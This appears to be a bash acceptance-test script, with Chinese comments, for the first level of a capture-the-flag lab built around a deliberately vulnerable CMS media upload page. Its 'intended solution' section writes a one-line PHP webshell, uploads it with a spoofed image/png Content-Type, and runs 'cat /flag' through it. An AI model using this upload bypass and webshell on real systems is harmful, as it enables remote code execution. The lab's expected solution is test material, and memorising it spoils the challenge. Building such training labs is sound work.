#!/usr/bin/env bash
# 第 01 关验收：正常业务 / 预期解 / 反例 / 无剧透 / 重置
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
PORT="${LAB_PORT:-8081}"
BASE="http://127.0.0.1:${PORT}"
FLAG="${LAB_FLAG-}"
[ -n "$FLAG" ] || FLAG="flag{local_$(openssl rand -hex 16)}"
COMPOSE=(docker compose -f "$HERE/docker/docker-compose.yaml")
TMP="$(mktemp -d)"
trap 'down; rm -rf "$TMP"' EXIT

pass=0; failn=0
ok()   { pass=$((pass+1)); printf '  ok   %s\n' "$1"; }
bad()  { failn=$((failn+1)); printf '  FAIL %s\n' "$1"; }
assert_contains() { local hay="$1" needle="$2" what="$3"; case "$hay" in *"$needle"*) ok "$what";; *) bad "$what（期望包含：$needle）";; esac; }
assert_not_contains() { local hay="$1" needle="$2" what="$3"; case "$hay" in *"$needle"*) bad "$what（不应包含：$needle）";; *) ok "$what";; esac; }

up()   { LAB_PORT="$PORT" LAB_FLAG="$FLAG" PALA_FLAG= "${COMPOSE[@]}" up -d --build --quiet-pull >/dev/null 2>&1; }
down() { "${COMPOSE[@]}" down -v >/dev/null 2>&1 || true; }
wait_up() {
  for _ in $(seq 1 40); do
    if curl -fsS --max-time 2 "$BASE/healthz.php" >/dev/null 2>&1; then return 0; fi
    sleep 0.5
  done
  echo "FAIL: 容器 30 秒内未就绪（$BASE/healthz.php）" >&2; exit 1
}

echo "== 第 01 关 · Folio CMS 媒体库 =="
down; up; wait_up

printf '\n[1] 正常业务\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "file=@$HERE/src/seed/hero-banner.png" "$BASE/upload.php")
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "file=@$HERE/src/seed/hero-banner.png" "$BASE/upload.php")
[ "$code" = "302" ] && ok "合法 PNG 上传返回 302" || bad "合法 PNG 上传返回 $code（期望 302）"
assert_contains "$redir" "uploaded=hero-banner.png" "跳转到媒体库并带上文件提示"
idx=$(curl -sS "$BASE/index.php")
assert_contains "$idx" "hero-banner.png" "媒体库列表出现新素材"
ctype=$(curl -sS -o /dev/null -w '%{content_type}' "$BASE/uploads/hero-banner.png")
assert_contains "$ctype" "image/png" "素材可直接访问且类型为 image/png"

printf '\n[2] 前端校验存在（客户端闸门）\n'
newpage=$(curl -sS "$BASE/media-new.php")
assert_contains "$newpage" "添加新媒体" "添加新媒体页可访问"
assert_contains "$newpage" "/_folio/assets/admin.js" "页面加载前端校验脚本"
js=$(curl -sS "$BASE/_folio/assets/admin.js")
assert_contains "$js" "'jpg', 'jpeg', 'png', 'gif', 'webp'" "前端脚本维护扩展名白名单"
assert_contains "$js" "仅支持 JPG / PNG / GIF / WebP" "前端给出用户可见的格式提示"
assert_contains "$js" "input.value = ''" "不合规文件会被前端清空"

printf '\n[3] 预期解\n'
cat > "$TMP/poc.php" <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "file=@$TMP/poc.php;type=image/png;filename=poc.php" "$BASE/upload.php")
[ "$code" = "302" ] && ok "脚本文件以 image/png 声明提交被接受（302）" || bad "脚本文件提交返回 $code（期望 302）"
assert_contains "$(curl -sS "$BASE/index.php")" "poc.php" "脚本文件出现在媒体库列表"
out=$(curl -sS "$BASE/uploads/poc.php?c=cat%20/flag")
assert_contains "$out" "$FLAG" "上传的脚本执行并读到 flag"

printf '\n[4] 反例\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "file=@$TMP/poc.php;type=text/x-php;filename=nope.php" "$BASE/upload.php")
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "file=@$TMP/poc.php;type=text/x-php;filename=nope.php" "$BASE/upload.php")
[ "$code" = "302" ] && assert_contains "$redir" "error=type" "声明非图片类型被拒绝" || bad "反例请求返回 $code（期望 302 错误跳转）"
code=$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/nope.php")
[ "$code" = "404" ] && ok "被拒绝的文件没有落盘（404）" || bad "被拒绝的文件仍可访问（$code）"
assert_not_contains "$(curl -sS "$BASE/index.php")" "nope.php" "媒体库列表没有出现被拒绝的文件"

printf '\n[5] 无剧透\n'
SPOIL='CVE-|漏洞|绕过|bypass|webshell|payload|exploit|WAF|flag{'
for page in / /index.php /media-new.php /_folio/assets/admin.js /module.php?m=主题; do
  body=$(curl -sS "$BASE$page" || true)
  hits=$(printf '%s' "$body" | grep -Eo "$SPOIL" | sort -u | tr '\n' ' ' || true)
  if [ -z "$hits" ]; then ok "$page 无机制关键词"; else bad "$page 命中关键词：$hits"; fi
done
errpage=$(curl -sS "$BASE/index.php?error=type")
assert_not_contains "$errpage" "MIME" "错误提示不暴露校验依据"
assert_not_contains "$errpage" "Content-Type" "错误提示不提请求头"

printf '\n[6] 重置\n'
down; up; wait_up
curl -sS -o /dev/null -F "file=@$TMP/poc.php;type=image/png;filename=poc2.php" "$BASE/upload.php"
out=$(curl -sS "$BASE/uploads/poc2.php?c=cat%20/flag")
assert_contains "$out" "$FLAG" "重置后同一路径仍然成立"

printf '\n结果：%d 项通过，%d 项失败\n' "$pass" "$failn"
[ "$failn" -eq 0 ]
